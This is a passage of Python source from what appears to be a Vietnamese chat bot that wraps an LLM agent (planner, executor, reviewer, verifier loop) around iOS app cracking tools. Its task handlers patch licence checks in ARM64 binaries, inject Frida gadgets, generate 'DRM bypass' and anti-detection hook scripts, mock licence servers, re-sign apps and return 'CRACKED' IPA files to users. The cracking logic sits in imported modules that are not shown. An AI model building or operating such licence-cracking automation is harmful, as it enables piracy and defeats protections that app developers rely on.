        if how != "json" and card:
            await card.log(f"⚠️ LLM trả {how} thay vì JSON — đã tự bóc")
        return action, how

    # mục 13: đúng 1 lượt nhắc, không lặp vô hạn
    if card:
        await card.log(f"↩️ {describe_parse_fail(raw)} → nhắc lại JSON thuần")
    messages.append({"role": "assistant", "content": truncate(raw, 1200)})
    messages.append({"role": "user", "content": JSON_ONLY_HINT})
    raw2 = await llm_chat(messages, temperature=0.0, max_tokens=1600)
    action2, how2 = parse_agent_action(raw2)
    return action2, how2


async def _llm_plan(card: Optional["Card"], system: str, payload: str) -> Dict[str, Any]:
    """Gọi LLM lấy JSON (plan/review); retry 1 lượt nếu fail."""
    messages = [
        {"role": "system", "content": system},
        {"role": "user", "content": payload},
    ]
    raw = await llm_chat(messages, temperature=0.2, max_tokens=900)
    obj = extract_json(raw)
    if not isinstance(obj, dict):
        if card:
            await card.log("↩️ planner/reviewer trả sai JSON → nhắc lại")
        messages.append({"role": "assistant", "content": truncate(raw, 900)})
        messages.append({"role": "user", "content": JSON_ONLY_HINT})
        raw = await llm_chat(messages, temperature=0.0, max_tokens=900)
        obj = extract_json(raw)
    return obj if isinstance(obj, dict) else {}


# ── 2.3 · mục 2: helpers cho verifier / tự sửa tool lỗi / nhớ ngữ cảnh dài ──
def _tool_failed(obs: str) -> bool:
    """Nhận diện tool trả lỗi (chuẩn '❌' hoặc traceback)."""
    s = str(obs or "").strip()
    if not s:
        return False
    if s.startswith("❌") or s.startswith("⚠️"):
        return True
    if "Traceback (most recent call last)" in s:
        return True
    low = s[:200].lower()
    return low.startswith("error:") or low.startswith("exception:")


def _tool_error_hint(tool: str, obs: str, dup_count: int = 0) -> str:
    """Sinh gợi ý tự sửa khi tool fail (đưa lại cho Executor)."""
    o = str(obs or "").lower()
    hints: List[str] = []
    if "không tìm thấy file" in o or "không tồn tại" in o or "not found" in o:
        hints.append("kiểm tra đường dẫn bằng list_files / run_shell ls rồi truyền path thật")
    if "không thấy" in o and "ipa" in o:
        hints.append("gọi list_files để xem file .ipa mới nhất trong workspace")
    if "modulenotfound" in o or "no module named" in o:
        hints.append("cài bằng run_shell: pip install <module> rồi gọi lại")
    if "cần capstone" in o or "cần keystone" in o:
        hints.append("run_shell pip install capstone keystone-engine")
    if "expect không khớp" in o or "không khớp" in o:
        hints.append("disassemble vùng đó để lấy instruction + offset thật, truyền expect_hex đúng")
    if "lệch" in o or "alignment" in o or "không chia hết" in o:
        hints.append("dùng disassemble xem instruction đầy đủ rồi patch đúng 4 byte")
    if "không map được vaddr" in o or "vaddr" in o:
        hints.append("truyền offset file trực tiếp (vaddr=false) hoặc lấy vaddr từ file_info")
    if "không tìm thấy key" in o or "không tìm thấy chuỗi" in o:
        hints.append("dùng strings/tìm trong binary để lấy chuỗi gốc đúng")
    if "timeout" in o or "quá " in o:
        hints.append("giảm phạm vi (offset/size nhỏ hơn) hoặc dùng timeout dài hơn")
    if not hints:
        hints.append("đọc lỗi, đổi tham số hoặc đổi hướng (tool khác) — không gọi lại y nguyên")
    if dup_count >= 2:
        hints.insert(0, f"BỊ CHẶN: bạn đã gọi `{tool}` với args y hệt {dup_count} lần và vẫn lỗi — "
                        "đổi cách khác ngay")
    return "GỢI Ý TỰ SỬA: " + "; ".join(hints)


def _coerce_score(v: Any) -> int:
    try:
        if isinstance(v, (int, float)):
            return max(0, min(100, int(v)))
        m = re.search(r"\d+", str(v or ""))
        return max(0, min(100, int(m.group()))) if m else 0
    except Exception:  # noqa: BLE001
        return 0


def _compact_transcript(transcript: List[str], limit_tokens: int,
                        keep_chars: int = 6000) -> List[str]:
    """2.3: nén ngữ cảnh dài — giữ đầu + đuôi, giữa gom thành digest ngắn.

    transcript[0] là NHIỆM VỤ/KẾ HOẠCH (không bao giờ bỏ).
    """
    if not transcript:
        return transcript
    total = sum(estimate_tokens(t) for t in transcript)
    if total <= max(1000, int(limit_tokens * 0.75)):
        return transcript
    head = transcript[0]
    tail: List[str] = []
    used = estimate_tokens(head)
    for piece in reversed(transcript[1:]):
        cost = estimate_tokens(piece)
        if used + cost > max(1500, int(limit_tokens * 0.6)) or sum(len(x) for x in tail) > keep_chars * 2:
            break
        tail.insert(0, piece)
        used += cost
    dropped = transcript[1:len(transcript) - len(tail)] if tail else transcript[1:]
    if not dropped:
        return transcript
    digest_lines: List[str] = []
    for piece in dropped:
        one = " ".join(str(piece).split())
        digest_lines.append("· " + truncate(one, 220))
    digest = ("BỘ NHỚ RÚT GỌN (các bước cũ — vẫn dùng được, đừng bỏ qua):\n"
              + "\n".join(digest_lines))
    digest = truncate(digest, max(1200, int(CFG.memory_digest_chars)))
    return [head, digest] + tail


async def agent_run(
    chat_id: int,
    user_id: int,
    task_text: str,
    card: Optional["Card"] = None,
    max_steps: Optional[int] = None,
) -> str:
    """Vòng lặp agent 1 role (bản 4.1, giữ nguyên hành vi + parser chặt hơn)."""
    if not llm_available():
        raise V89Error("chưa có LLM key — thêm GEMINI/GROQ/DEEPSEEK/OPENROUTER vào .env")
    steps = int(max_steps or CFG.max_steps)
    box = ToolBox41(user_id, chat_id)
    memory_hint = await asyncio.to_thread(search_memory, user_id, task_text, 3)
    base_prompt = (
        f"NHIỆM VỤ: {task_text}\n"
        + (f"\nKÝ ỨC/RAG LIÊN QUAN:\n{truncate(memory_hint, 3000)}\n" if memory_hint else "")
        + f"\nFILE ĐANG GIỮ: {_current_file(user_id) or '(không có)'}\n"
    )
    transcript: List[str] = [base_prompt]
    system = AGENT_SYSTEM.format(
        mode_hint=MODE_HINTS.get(get_mode(user_id), MODE_HINTS["normal"]),
        max_steps=steps, catalog=box.catalog(),
    )
    last_final = ""
    for step in range(1, steps + 1):
        if card:
            card.check_cancel()
            await card.step(min(95, 5 + step * 90 // steps), f"agent bước {step}/{steps}")
        data, how = await _llm_action(system, transcript, card)
        if not isinstance(data, dict):
            transcript.append(f"[bước {step}] trả lời không bóc được: {describe_parse_fail('')}")
            continue
        if data.get("final"):
            last_final = str(data["final"])
            save_memory(user_id, f"[agent] {truncate(task_text, 200)} → {truncate(last_final, 400)}")
            break
        tool = str(data.get("tool") or "").strip()
        args = data.get("args") or {}
        thought = str(data.get("thought") or "")
        if not tool:
            last_final = str(data.get("final") or thought or "")
            break
        if card:
            await card.log(f"🔧 {tool}: {truncate(json.dumps(args, ensure_ascii=False), 90)}")
        observation = await box.call(tool, args if isinstance(args, dict) else {})
        transcript.append(
            f"[bước {step}] thought: {thought}\n"
            f"tool: {tool} {json.dumps(args, ensure_ascii=False)[:400]}\n"
            f"kết quả:\n{truncate(observation, 3500)}"
        )
    if not last_final:
        last_final = "⚠️ Agent chạy hết số bước mà chưa chốt được kết quả. Xem log ở trên rồi /retry hoặc mô tả lại cụ thể hơn."
    return last_final


async def agent_run_multi(
    chat_id: int,
    user_id: int,
    task_text: str,
    card: Optional["Card"] = None,
    max_steps: Optional[int] = None,
) -> str:
    """2.3 — Planner → Executor → Reviewer → Verifier, cùng 1 loop.

    2.3 thêm:
      • VERIFIER chấm điểm 0-100 trước khi chốt final (điểm < AGENT_VERIFY_MIN →
        quay lại Executor với danh sách vấn đề)
      • tool trả ❌ → tự sửa: đưa lỗi + gợi ý vào transcript, chặn gọi lại y hệt
      • ngữ cảnh dài → _compact_transcript (giữ nhiệm vụ + digest bước cũ + đuôi)
    """
    if not llm_available():
        raise V89Error("chưa có LLM key — thêm GEMINI/GROQ/DEEPSEEK/OPENROUTER vào .env")
    steps = int(max_steps or CFG.max_steps)
    box = ToolBox41(user_id, chat_id)
    catalog = box.catalog()
    mode_hint = MODE_HINTS.get(get_mode(user_id), MODE_HINTS["normal"])
    memory_hint = await asyncio.to_thread(search_memory, user_id, task_text, 3)
    current_file = str(_current_file(user_id) or "(không có)")
    # ── 1. PLANNER ──────────────────────────────────────────────────────────
    if card:
        await card.step(6, "planner: chia bước…")
    plan_payload = (
        f"NHIỆM VỤ: {task_text}\nFILE ĐANG GIỮ: {current_file}\n"
        + (f"KÝ ỨC/RAG:\n{truncate(memory_hint, 2500)}\n" if memory_hint else "")
        + f"NGÂN SÁCH: {steps} bước tool."
    )
    plan_obj = await _llm_plan(card, PLANNER_SYSTEM.format(mode_hint=mode_hint, catalog=catalog),
                               plan_payload)
    plan = plan_obj.get("plan") or []
    if not isinstance(plan, list):
        plan = [str(plan)]
    success = str(plan_obj.get("success") or "")
    if card and plan:
        await card.log("🧭 Kế hoạch: " + " → ".join(truncate(str(s), 60) for s in plan[:7]))

    # ── 2+3. EXECUTOR ↔ REVIEWER ↔ VERIFIER ─────────────────────────────────
    executor_system = AGENT_SYSTEM.format(mode_hint=mode_hint, max_steps=steps, catalog=catalog)
    transcript: List[str] = [
        f"NHIỆM VỤ: {task_text}\n"
        f"FILE ĐANG GIỮ: {current_file}\n"
        + (f"KÝ ỨC/RAG:\n{truncate(memory_hint, 2500)}\n" if memory_hint else "")
        + ("KẾ HOẠCH (theo Planner, được phép điều chỉnh nếu thực tế khác):\n"
           + "\n".join(f"  {i + 1}. {s}" for i, s in enumerate(plan[:7]))
           + (f"\nTIÊU CHÍ XONG: {success}" if success else ""))
    ]

    last_final = ""
    review_round = 0
    verify_round = 0
    step = 0
    tool_failures = 0
    call_sigs: Dict[str, int] = {}
    step_notes: List[str] = []
    verify_budget = max(1, CFG.verify_rounds)

    while step < steps:
        step += 1
        if card:
            card.check_cancel()
            await card.step(min(94, 8 + step * 86 // steps),
                            f"executor bước {step}/{steps}"
                            + (f" · review {review_round}" if review_round else "")
                            + (f" · verify {verify_round}" if verify_round else ""))
        # nhớ ngữ cảnh dài: nén transcript trước khi gọi LLM
        transcript = _compact_transcript(transcript, CFG.context_token_limit)
        data, how = await _llm_action(executor_system, transcript, card)
        if not isinstance(data, dict):
            transcript.append(f"[bước {step}] {describe_parse_fail('')}")
            continue
        if data.get("final"):
            candidate = str(data["final"])
            # ── REVIEWER ──
            if review_round < CFG.review_rounds:
                if card:
                    await card.step(min(96, 10 + step * 86 // steps), "reviewer: kiểm tra kết quả…")
                review_payload = (
                    f"NHIỆM VỤ GỐC: {task_text}\nKẾ HOẠCH: {json.dumps(plan, ensure_ascii=False)}\n"
                    f"TIÊU CHÍ XONG: {success or '(không nêu)'}\n"
                    f"KẾT QUẢ EXECUTOR ĐỊNH TRẢ:\n{truncate(candidate, 2500)}\n"
                    f"BẰNG CHỨNG TOOL (tóm tắt):\n{truncate(chr(10).join(transcript[-6:]), 2500)}"
                )
                verdict = await _llm_plan(card, REVIEWER_SYSTEM, review_payload)
                if str(verdict.get("verdict", "")).lower() == "retry":
                    review_round += 1
                    hint = str(verdict.get("hint") or verdict.get("reason") or "")
                    if card:
                        await card.log(f"🔁 Reviewer: {truncate(hint or verdict.get('reason', ''), 120)}")
                    transcript.append(
                        f"[reviewer lượt {review_round}] chưa đạt: {verdict.get('reason', '')}\n"
                        f"VIỆC CẦN LÀM TIẾP: {hint}\n"
                        f"(Kết quả vừa định trả, đừng lặp lại nguyên văn: {truncate(candidate, 600)})"
                    )
                    continue
                if card:
                    await card.log(f"✅ Reviewer: {truncate(str(verdict.get('reason', 'pass')), 100)}")

            # ── VERIFIER (2.3): chấm điểm cuối trước khi final ──
            if CFG.verify_enabled and verify_round < verify_budget:
                verify_round += 1
                if card:
                    await card.step(min(97, 12 + step * 86 // steps),
                                    f"verifier: chấm điểm ({verify_round}/{verify_budget})…")
                verify_payload = (
                    f"NHIỆM VỤ GỐC: {task_text}\n"
                    f"KẾ HOẠCH: {json.dumps(plan, ensure_ascii=False)}\n"
                    f"TIÊU CHÍ XONG: {success or '(không nêu)'}\n"
                    f"KẾT QUẢ ĐỊNH TRẢ:\n{truncate(candidate, 2500)}\n"
                    f"BẰNG CHỨNG TOOL (các bước gần nhất):\n"
                    f"{truncate(chr(10).join(transcript[-6:]), 3000)}"
                )
                vj = await _llm_plan(card, VERIFIER_SYSTEM, verify_payload)
                score = _coerce_score(vj.get("score"))
                issues = vj.get("issues") or []
                if not isinstance(issues, list):
                    issues = [str(issues)]
                vhint = str(vj.get("hint") or "")
                want_retry = (str(vj.get("verdict", "")).lower() == "retry"
                              or score < CFG.verify_min)
                if want_retry and verify_round <= verify_budget:
                    review_round += 1
                    if card:
                        await card.log(
                            f"🎯 Verifier {score}/100 → làm lại: "
                            + truncate(vhint or "; ".join(map(str, issues)) or "chưa đạt", 120))
                    transcript.append(
                        f"[verifier lượt {verify_round}] ĐIỂM {score}/100 < {CFG.verify_min} → chưa đạt.\n"
                        f"VẤN ĐỀ: {'; '.join(map(str, issues[:6])) or vj.get('reason', '')}\n"
                        f"VIỆC CẦN LÀM: {vhint}\n"
                        f"(Kết quả vừa định trả — đừng lặp lại nguyên văn: {truncate(candidate, 500)})"
                    )
                    continue
                if card:
                    await card.log(f"🎯 Verifier: {score}/100 — đạt")
            last_final = candidate
            break

        tool = str(data.get("tool") or "").strip()
        args = data.get("args") or {}
        thought = str(data.get("thought") or "")
        if not tool:
            last_final = str(data.get("final") or thought or "")
            break
        if card:
            await card.log(f"🔧 {tool}: {truncate(json.dumps(args, ensure_ascii=False), 90)}")

        # 2.3: chống lặp vô ích — cùng tool + cùng args gọi quá 2 lần thì chặn
        sig = (f"{tool}::"
               f"{json.dumps(args if isinstance(args, dict) else {}, sort_keys=True, ensure_ascii=False)[:180]}")
        call_sigs[sig] = call_sigs.get(sig, 0) + 1
        if call_sigs[sig] > 2:
            transcript.append(
                f"[bước {step}] BỊ CHẶN: đã gọi `{tool}` với args y hệt {call_sigs[sig] - 1} lần "
                "mà không đổi gì → KHÔNG gọi lại. Đổi tham số hoặc dùng tool khác ngay.")
            step_notes.append(f"b{step}:{tool}=blocked")
            continue

        observation = await box.call(tool, args if isinstance(args, dict) else {})
        failed = _tool_failed(observation)
        if failed:
            tool_failures += 1
            step_notes.append(f"b{step}:{tool}=LỖI")
            transcript.append(
                f"[bước {step}] thought: {thought}\n"
                f"tool: {tool} {json.dumps(args, ensure_ascii=False)[:400]}\n"
                f"KẾT QUẢ TOOL (LỖI):\n{truncate(observation, 2000)}\n"
                f"{_tool_error_hint(tool, observation, call_sigs[sig])}"
            )
        else:
            step_notes.append(f"b{step}:{tool}=ok")
            transcript.append(
                f"[bước {step}] thought: {thought}\n"
                f"tool: {tool} {json.dumps(args, ensure_ascii=False)[:400]}\n"
                f"kết quả:\n{truncate(observation, 3500)}"
            )

    if not last_final:
        last_final = ("⚠️ Hết ngân sách bước mà Planner/Executor chưa chốt được. "
                      "Xem log, rồi /retry hoặc mô tả hẹp hơn (kèm đường dẫn file).")
    if tool_failures and card:
        await card.log(f"📊 Tổng kết: {tool_failures} lần tool lỗi, {step} bước, "
                       f"review {review_round}, verify {verify_round}")
    save_memory(user_id, f"[agent-multi] {truncate(task_text, 200)} → {truncate(last_final, 400)}")
    return last_final


async def agent_dispatch(
    chat_id: int,
    user_id: int,
    task_text: str,
    card: Optional["Card"] = None,
    max_steps: Optional[int] = None,
) -> str:
    """Chọn chế độ theo AGENT_MODE; multi lỗi thì hạ cấp về single (không mất việc)."""
    if AGENT_MODE != "single":
        try:
            return await agent_run_multi(chat_id, user_id, task_text, card, max_steps)
        except Exception as exc:  # noqa: BLE001
            log.warning("agent multi lỗi → fallback single: %s", exc)
            # nếu đã tiêu bước thì vẫn thử lại bằng loop đơn giản
    return await agent_run(chat_id, user_id, task_text, card, max_steps)


# ═══════════════════════════════════════════════════════════════════════════════
# 26.12  TASK HANDLER CHO CÁC LỆNH CŨ (retry được vì payload giữ nguyên)
# ═══════════════════════════════════════════════════════════════════════════════
async def task_legacy(card: "Card", task: Task) -> None:
    op = str(task.payload.get("op") or "")
    p = task.payload
    uid, chat = task.user_id, task.chat_id
    ipa = Path(str(p.get("path") or "")) if p.get("path") else None

    # ── 3.0 · LICENSE CRACK — engine S1–S11, chạy mọi runtime ──────────────
    # ── 3.0a · IPA MASTER — pipeline đầy đủ (smartrouter: ipamaster) ──
    if op == "ipa_master_crack":
        if _ipa_master is None:
            raise V89Error("thiếu module ipa_master.py")
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file IPA — gửi file lên trước")
        work = user_dir(uid) / "ipamaster" / f"{slugify(ipa.stem)}_{int(time.time())}"
        await card.step(6, "IPA MASTER · giải nén → FairPlay → quét gate ObjC → "
                          "vá ARM64 → ký ad-hoc → verify từng byte")
        rep = await run_blocking(
            card, _ipa_master.crack, str(ipa), str(work),
            str(p.get("mode") or "auto"),
            list(p.get("extra_selectors") or []),
            int(p.get("max_patches") or 600))
        await card.step(88, "gom báo cáo + artifact…")
        await send_html(chat, truncate(_ipa_master.format_report(rep), 3400))
        out = rep.get("out_ipa")
        if out and Path(str(out)).exists():
            await send_doc(chat, Path(str(out)), "📦 IPA đã vá + ký")
        if rep.get("ok"):
            await card.finish("✅ IPA MASTER xong")
        else:
            await card.finish("⚠️ " + str(rep.get("error") or "chưa vá được — xem báo cáo"))
        return

    # ── 3.0b · U1 / U1-inject / FRIDA FULL (smartrouter: u1*, frida_full) ──
    if op in ("u1", "u1net", "u1state", "u1anti"):
        if _u1 is None:
            raise V89Error("thiếu module universal.py")
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file — gửi IPA/binary lên trước")
        work = user_dir(uid) / "u1" / f"{slugify(ipa.stem)}_{int(time.time())}"
        await card.step(8, "🧠 U1 — phân tích runtime → chiến lược → sinh hook")
        if op == "u1":
            res = await run_blocking(card, _u1.universal_crack, ipa, work)
            if not res.get("ok"):
                raise V89Error(str(res.get("error") or "U1 thất bại"))
            await send_html(chat, truncate(_u1.summarize(res), 3400))
            if res.get("report") and Path(str(res["report"])).exists():
                await send_doc(chat, Path(str(res["report"])), "📄 Báo cáo U1")
            inj = res.get("inject") or {}
            if inj.get("ok") and inj.get("out"):
                await send_doc(chat, Path(str(inj["out"])), "📦 IPA đã chèn dylib")
            hooks_dir = work / "hooks"
            if hooks_dir.is_dir():
                zpath = work / "u1_hooks.zip"
                with zipfile.ZipFile(zpath, "w", zipfile.ZIP_DEFLATED) as zf:
                    for f in hooks_dir.iterdir():
                        zf.write(f, f.name)
                await send_doc(chat, zpath, "🎣 hook JS (net/state/antidetect/runtime)")
            await card.finish("✅ U1 xong")
            return
        facts = await run_blocking(card, _u1.analyze_bundle, ipa, work)
        if not facts.get("ok"):
            raise V89Error(str(facts.get("error") or "không đọc được bundle"))
        hooks = _u1.gen_hooks(facts)
        want = {"u1net": "hook_net.js", "u1state": "hook_state.js",
                "u1anti": "hook_antidetect.js"}[op]
        code = hooks.get(want)
        if not code:
            raise V89Error(f"không sinh được {want}")
        await _send_script(chat, want, code, f"🎣 {want} · {facts.get('bundle_id')}")
        await card.finish("✅ hook JS đã gửi")
        return

    if op == "u1inject":
        if _u1 is None:
            raise V89Error("thiếu module universal.py")
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file — gửi IPA/binary lên trước")
        dylib = str(p.get("dylib") or "@executable_path/Frameworks/FridaGadget.dylib")
        work = user_dir(uid) / "u1" / f"inj_{int(time.time())}"
        await card.step(10, f"💉 Inject {Path(dylib).name}")
        if ipa.suffix.lower() == ".ipa":
            res = await run_blocking(card, _u1.build_patched_ipa, ipa, work, dylib)
        else:
            dst = ipa.with_suffix(ipa.suffix + ".u1")
            res = await run_blocking(card, _u1.inject_binary_file, ipa, dylib, dst)
            if res.get("ok"):
                res["out"] = str(dst)
        if not res.get("ok"):
            raise V89Error(f"{res.get('error')} — dùng frida -U -f <bundle> -l u1_all.js")
        method = res.get("method") or (res.get("inject") or {}).get("method")
        await send_doc(chat, Path(str(res["out"])), f"💉 chèn bằng {method}")
        await card.finish("✅ đã inject")
        return

    if op == "frida_full":
        await card.step(30, "🧬 sinh frida_full.js (SwiftUI/ObjC/Flutter/Unity/RN)")
        await _send_script(chat, "frida_full.js", gen_full_swiftui(),
                           "📜 Frida full DRM bypass (đa runtime)")
        await card.finish("✅ script đã gửi")
        return

    if op == "lccrack":
        if _lc is None:
            raise V89Error("thiếu module licensecrack.py")
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file IPA — gửi file lên trước")
        work = user_dir(uid) / "lc" / f"{slugify(ipa.stem)}_{int(time.time())}"
        await card.step(4, "licensecrack · import → bool → gate → chuỗi license → "
                          "symbol → antidebug → chữ ký server → xref")
        eng = _lc.Engine(ipa, work / "engine", dry_run=bool(p.get("dry_run")))
        out = work / f"{ipa.stem}_CRACKED.ipa"
        rep = await run_blocking(card, eng.run, out)
        verdict = rep.get("verdict")
        steps = [st for st in (rep.get("steps") or []) if st.get("detail")]
        await card.step(80, "gom báo cáo + kit…")
        head = ["<b>🔑 LICENSE CRACK (S1–S11)</b>"]
        head.append(f"verdict: <b>{html.escape(str(verdict))}</b>")
        for st in steps[:12]:
            mark = "OK" if st.get("ok") else "—"
            head.append(f"[{mark}] {html.escape(str(st.get('step')))}: "
                        f"{html.escape(str(st.get('detail'))[:160])}")
        await send_html(chat, "<pre>" + "\n".join(head)[:3300] + "</pre>")
        if verdict == "PATCHED":
            kit = work / "kit"
            files = await run_blocking(card, _lc.write_kit, eng, kit)
            ok_js, err_js = _lc.check_js(kit / "hooks.js")
            if out.exists():
                await send_doc(chat, out, "📦 IPA đã vá (verify từng byte)")
            with contextlib.suppress(Exception):
                zpath = shutil.make_archive(str(work / "LC_KIT"), "zip", str(kit))
                await send_doc(chat, Path(zpath), "🔧 Kit: hook Frida + mock server + resign.sh")
            counts = rep.get("counts") or {}
            await card.finish(
                "[OK] Crack xong — " + ", ".join(f"{k}={v}" for k, v in counts.items()) +
                f" · hooks.js {'OK' if ok_js else 'LỖI'}")
        elif verdict == "FAIRPLAY_ENCRYPTED":
            await card.finish("[!] FairPlay còn bật — phải dump binary từ máy đã jailbreak")
        elif verdict == "NO_PATCH":
            await card.finish("[!] CHƯA crack — không tìm thấy điểm vá, cần hook runtime")
        else:
            await card.finish(f"[!] {verdict} — xem báo cáo")
        return

    # ── 3.1 · MEGA CRACK ALL — một câu chạy hết 12 bước ────────────────────
    if op == "mega":
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file IPA — gửi file lên trước")
        import mega as MEGA

        work = user_dir(uid) / "mega" / f"{slugify(ipa.stem)}_{int(time.time())}"
        loop = asyncio.get_running_loop()
        await card.step(2, "MEGA · chạy hết: unpack → classify → analyze → detect → "
                          "patch → hook → resign → repack")

        def _prog(pct: int, msg: str) -> None:
            try:
                asyncio.run_coroutine_threadsafe(
                    card.step(max(2, min(98, int(pct))), str(msg)[:120]), loop)
            except Exception:  # pragma: no cover - card hỏng/huỷ thì thôi
                pass

        res = await run_blocking(
            card, MEGA.run, ipa, work,
            udid=str(p.get("udid") or ""),
            key_old=str(p.get("old") or ""),
            key_new=str(p.get("new") or p.get("new_key") or ""),
            mock_host=str(p.get("mock_host") or p.get("host") or ""),
            port=int(p.get("port") or 8080),
            progress=_prog)

        await card.step(99, "gom báo cáo + kit…")
        txt = MEGA.summarize(res)
        await send_html(chat, "<b>💥 MEGA CRACK ALL</b>\n<pre>" + html.escape(txt[:3200]) + "</pre>")
        kit = Path(str(res.get("kit") or "")) if res.get("kit") else None
        new_ipa = Path(str(res.get("ipa") or "")) if res.get("ipa") else None
        if new_ipa and new_ipa.exists() and (not kit or new_ipa != kit):
            await send_doc(chat, new_ipa, "📦 IPA đã xử lý")
        if kit and kit.exists():
            await send_doc(chat, kit, "🔧 Kit: IPA + hook Frida + báo cáo")
        if res.get("ok"):
            await card.finish(
                f"[OK] MEGA xong — vá/hook thật, "
                f"{res.get('ok_count')}/{res.get('total')} bước OK")
        elif res.get("encrypted_fairplay"):
            await card.finish("[!] IPA còn mã hoá FairPlay — KHÔNG vá tĩnh được, "
                              "cần dump binary từ máy đã jailbreak")
        else:
            await card.finish("[!] Chạy xong nhưng CHƯA crack được — xem mục 7 trong báo cáo")
        return

    # ── U2 · RUNTIME ENGINES (chat: "soi cái ipa này đi") ──────────────────
    if op in ("u2", "u2_flutter", "u2_unity", "u2_swift", "u2_hermes", "u2_native"):
        if _u2 is None:
            raise V89Error("thiếu module runtime_u2.py")
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file IPA — gửi file lên trước")
        eng = op.split("_", 1)[1] if "_" in op else ""
        work = user_dir(uid) / "u2" / f"{slugify(ipa.stem)}_{int(time.time())}"
        await card.step(12, f"U2 · detect runtime ({eng or 'auto'})…")
        res = await run_blocking(card, _u2.run_u2, ipa, work, [eng] if eng else None)
        if not res.get("ok"):
            raise V89Error(str(res.get("error") or "U2 lỗi"))
        await card.step(80, "gửi báo cáo + hook…")
        await send_html(chat, truncate(_u2.summarize(res), 3400))
        if res.get("report") and Path(res["report"]).exists():
            await send_doc(chat, Path(res["report"]), "📄 Báo cáo U2")
        if res.get("hooks_zip") and Path(res["hooks_zip"]).exists():
            await send_doc(chat, Path(res["hooks_zip"]), "🎣 Hook U2 (theo từng runtime)")
        if res.get("patches"):
            with contextlib.suppress(Exception):
                await send_text_as_file(
                    chat, json.dumps(res["patches"], ensure_ascii=False, indent=1),
                    "u2_patches.json", f"🩹 {len(res['patches'])} patch gợi ý (cùng độ dài)")
        await card.finish("✅ U2 xong")
        return

    if op in ("crack_static", "inject_frida", "patch_key", "extract_api", "strings_ipa"):
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file IPA — gửi file lên trước")
        work = user_dir(uid) / "work"
        work.mkdir(parents=True, exist_ok=True)
        await card.step(20, f"{op} · {ipa.name}…")
        if op == "crack_static":
            out, note = await run_blocking(card, ipa_crack_static, ipa, work)
        elif op == "inject_frida":
            out, note = await ipa_inject_frida(ipa, work, card)
        elif op == "patch_key":
            out, note = await run_blocking(card, ipa_patch_key, ipa,
                                           str(p.get("old") or ""), str(p.get("new") or ""), work)
        elif op == "extract_api":
            out, note = await run_blocking(card, api_extract_from_ipa, ipa, work)
        else:
            out, note = await run_blocking(card, ipa_keyword_strings, ipa, work)
        await card.step(85, "gửi kết quả…")
        await send_html(chat, note)
        if out and Path(out).exists():
            await send_doc(chat, Path(out), f"📦 {Path(out).name}")
        await card.finish("✅ Xong")
        return

    # ── 4.6 · OWNGATE: gate license riêng (inject → dylib → config → ký) ──────
    if op == "owngate":
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file IPA — gửi file lên trước")
        work = user_dir(uid) / "gate" / f"{slugify(ipa.stem)}_{int(time.time())}"
        work.mkdir(parents=True, exist_ok=True)
        await card.step(10, f"OWNGATE · {ipa.name}…")
        out, note = await ipa_owngate_inject(ipa, work, card, uid, p)
        await card.step(90, "gửi kết quả…")
        await send_html(chat, note)
        if out and Path(out).exists():
            await send_doc(chat, Path(out), f"📦 {Path(out).name}")
        await card.finish("✅ OWNGATE xong")
        return

    if op == "crack_sop":
        await crack_sop(card, task)
        return

    # ── 2.3 · mục 1: SOP crack IPA + server key (an toàn) ──────────────────
    if op == "serverkey_crack":
        if _rekit is None:
            raise V89Error("thiếu module rekit.py")
        if not ipa or not ipa.exists():
            raise V89Error("chưa có file IPA — gửi file lên trước")
        work = user_dir(uid) / "serverkey" / f"{slugify(ipa.stem)}_{int(time.time())}"
        await card.step(10, "B0 · phân loại server key (UDID / license tool / FairPlay)…")
        res = await run_blocking(card, _rekit.serverkey_sop, ipa, work,
                                 str(p.get("udid") or "") or None)
        if not res.get("ok"):
            raise V89Error(str(res.get("error") or "server-key SOP lỗi"))
        await card.step(85, "gửi báo cáo…")
        await send_html(chat, truncate("\n".join(res.get("notes") or []), 3500))
        with contextlib.suppress(Exception):
            await send_doc(chat, Path(res["report"]), "📄 Báo cáo server key")
        with contextlib.suppress(Exception):
            await send_doc(chat, Path(res["artifacts_zip"]), "📦 Hook + mock + endpoints")
        if res.get("patched_ipa") and Path(res["patched_ipa"]).exists():
            with contextlib.suppress(Exception):
                await send_doc(chat, Path(res["patched_ipa"]), "💊 IPA vá tĩnh (an toàn)")
        await card.finish("✅ Server-key SOP xong")
        return

    # ── 2.3 · mục 3: sửa source đa ngôn ngữ trong zip ─────────────────────
    if op == "srcpatch":
        if _srcpatch is None:
            raise V89Error("thiếu module srcpatch.py")
        zpath = Path(str(p.get("path") or ""))
        if not zpath.exists() or not zipfile.is_zipfile(zpath):
            raise V89Error("không thấy file zip hợp lệ")
        edits = p.get("edits")
        instruction = str(p.get("instruction") or "")
        if not edits and instruction:
            await card.step(15, "đọc cấu trúc source trong zip…")
            summary = await run_blocking(card, _srcpatch.structure_summary, zpath, 40, 12)
            if not llm_available():
                raise V89Error("cần LLM key cho chế độ instruction, hoặc truyền edits")
            await card.step(35, "AI đề xuất edit…")
            try:
                edits = await llm_json(
                    f"ZIP: {zpath.name}\nCẤU TRÚC:\n{truncate(summary, 12000)}\n\n"
                    f"YÊU CẦU SỬA: {instruction}\n\n"
                    'Trả JSON array: [{"file":"đường/dẫn/hoặc/glob","find":"...",'
                    '"replace":"...","all":false}] hoặc "regex"/"count". Chỉ JSON array.',
                    system="Chỉ JSON array edit, không markdown.", max_tokens=3000)
            except Exception as exc:  # noqa: BLE001
                raise V89Error(f"AI đề xuất edit lỗi: {exc}") from exc
            if isinstance(edits, dict):
                edits = edits.get("edits") or edits.get("list") or []
        if not edits:
            raise V89Error("không có edit nào (cần edits hoặc instruction)")
        await card.step(60, f"patch {len(edits)} edit (backup + validate)…")
        out_dir = user_dir(uid) / "srcpatch"
        out_dir.mkdir(parents=True, exist_ok=True)
        ts = int(time.time())
        res = await run_blocking(card, _srcpatch.patch_zip, zpath, edits,
                                 out_dir / f"{zpath.stem}_patched_{ts}.zip",
                                 out_dir / f"{zpath.stem}_backup_{ts}",
                                 out_dir / f"{zpath.stem}_patched_{ts}.diff")
        if not res.get("ok"):
            raise V89Error("không sửa được: "
                           + json.dumps(res.get("failed") or res.get("error"),
                                        ensure_ascii=False)[:600])
